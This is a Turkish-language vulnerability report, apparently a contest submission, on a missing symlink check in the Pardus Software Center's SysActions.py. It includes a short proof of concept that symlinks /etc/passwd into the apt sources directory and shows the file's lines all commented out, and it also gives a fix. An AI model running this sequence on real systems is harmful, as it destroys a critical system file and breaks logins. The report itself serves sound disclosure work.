<!-- Original TEKNOFEST / Pardus 2026 contest submission (Turkish, as sent).
     Personal data (name, e-mail) removed for privacy. The English write-up,
     PoC scripts and fixes are under ../findings/. -->

# Pardus Software Center - SysActions Symlink

**Gönderim tarihi:** 2026-06-23 · Pardus Hata Yakalama ve Öneri Yarışması 2026

```
═══════════════════════════════════════════════════════════════════════════════
BAŞLIK: SysActions.py correctsourceslist() Fonksiyonunda Sembolik Bağlantı
        Kontrolü Eksikliği - Tam Sistem Çöküşü
═══════════════════════════════════════════════════════════════════════════════

ÖZET:
SysActions.py'daki correctsourceslist() fonksiyonu, /etc/apt/sources.list.d/
dizinindeki dosyaları okurken/yazarken symlink kontrolü yapmamaktadır.
Kötü amaçlı bir symlink, kritik dosyaların (/etc/passwd) bozulmasına neden olur.

ETKİLENEN BİLEŞEN:
Dosya: /usr/share/pardus/pardus-software/src/SysActions.py
Fonksiyon: correctsourceslist()

ZAFİYETLİ KOD:
    with open(os.path.join(sdir, slist), "w") as swrite:
        swrite.writelines(commented)   # SYMLINK HEDEFİNE YAZAR!

CVSS 3.1: 7.1 (YÜKSEK)
Vektör: CVSS:3.1/AV:L/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H

PoC:
  $ sudo ln -sf /etc/passwd /etc/apt/sources.list.d/test_poc.list
  $ pkexec /usr/share/pardus/pardus-software/src/SysActions.py fixapt
  $ cat /etc/passwd | head -5
  #root:x:0:0:root:/root:/bin/bash
  #daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
  #bin:x:2:2:bin:/bin:/usr/sbin/nologin
  #sys:x:3:3:sys:/dev:/usr/sbin/nologin
  #sync:x:4:65534:sync:/bin:/bin/sync
  # TÜM SATIRLAR # İLE YORUM SATIRINA ÇEVRİLMİŞ!

DÜZELTME:
  if os.path.islink(filepath):
      print(f"UYARI: Sembolik bağlantı atlanıyor: {filepath}")
      continue
```
